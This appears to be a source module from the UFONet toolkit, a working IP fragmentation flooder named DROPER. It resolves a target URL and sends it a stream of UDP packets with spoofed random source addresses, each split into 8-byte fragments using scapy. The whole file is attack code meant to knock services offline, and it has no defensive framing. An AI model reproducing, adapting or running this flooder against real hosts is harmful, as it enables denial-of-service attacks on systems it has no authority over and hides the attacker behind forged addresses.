#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import sys, random, socket
from urllib.parse import urlparse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

# UFONet IP FRAGMENTATION flooder (DROPER)
def randIP():
    ip = ".".join(map(str, (random.randint(0,255)for _ in range(4))))
    return ip

def randInt():
    x = random.randint(1,65535) # TCP ports
    return x

def droperize(ip, sport, rounds):
    n=0
    try:
        for x in range (0,int(rounds)):
            n=n+1
            s_zombie_port = randInt() 
            IP_p = IP()
            IP_p.src = randIP()
            try:
                IP_p.dst = ip
            except (OSError, socket.error, ssl.SSLError, Scapy_Exception):
                print("[Error] [AI] [DROPER] Imposible to resolve IP from 'target' -> [Aborting!]\n")
                break
            TCP_l = TCP()
            TCP_l.sport = s_zombie_port
            TCP_l.dport = sport
            try:
                payload="A"*254+"B"*2 # 256b = 32frags @ 8B
                packet=IP(src=IP_p.src,dst=IP_p.dst,id=12345)/UDP(sport=TCP_l.sport,dport=TCP_l.dport)/payload
                frags=fragment(packet,fragsize=8) # fragment size (min allowed by IP spec)
                for f in frags:
                    send(f, verbose=0)
                print("[Info] [AI] [DROPER] Firing 'deuterium bosons' ["+str(n)+"] -> [DROPING!]")
                time.sleep(1) # sleep time required for balanced sucess
            except (OSError, socket.error, ssl.SSLError, Scapy_Exception):
                print("[Error] [AI] [DROPER] Failed to engage with 'deuterium bosons' ["+str(n)+"]")
    except Exception:  # was: bare except
        print("[Error] [AI] [DROPER] Failing to engage... -> Is still target online? -> [Checking!]")

class DROPER(object):
    def attacking(self, target, rounds):
        print("[Info] [AI] 'IP FRAGMENTATION' (DROPER) is ready to fire: [" , rounds, "deuterium bosons ]")
        if target.startswith('http://'):
            target = target.replace('http://','')
            sport = 80
        elif target.startswith('https://'):
            target = target.replace('https://','')
            sport = 443
        try:
            ip = socket.gethostbyname(target)
        except (OSError, socket.error, ssl.SSLError):
            try:
                import dns.resolver
                r = dns.resolver.Resolver()
                from core._dns_pool import random_resolvers; r.nameservers = random_resolvers(2)
                url = urlparse(target)
                a = r.resolve(url.netloc, "A") # A record
                for rd in a:
                    ip = str(rd)
            except Exception:  # was: bare except
                ip = target
        if ip == "127.0.0.1" or ip == "localhost":
            print("[Info] [AI] [DROPER] Sending message '1/0 %====D 2 Ur ;-0' to 'localhost' -> [OK!]\n")
            return
        droperize(ip, sport, rounds) # attack with DROPER using threading
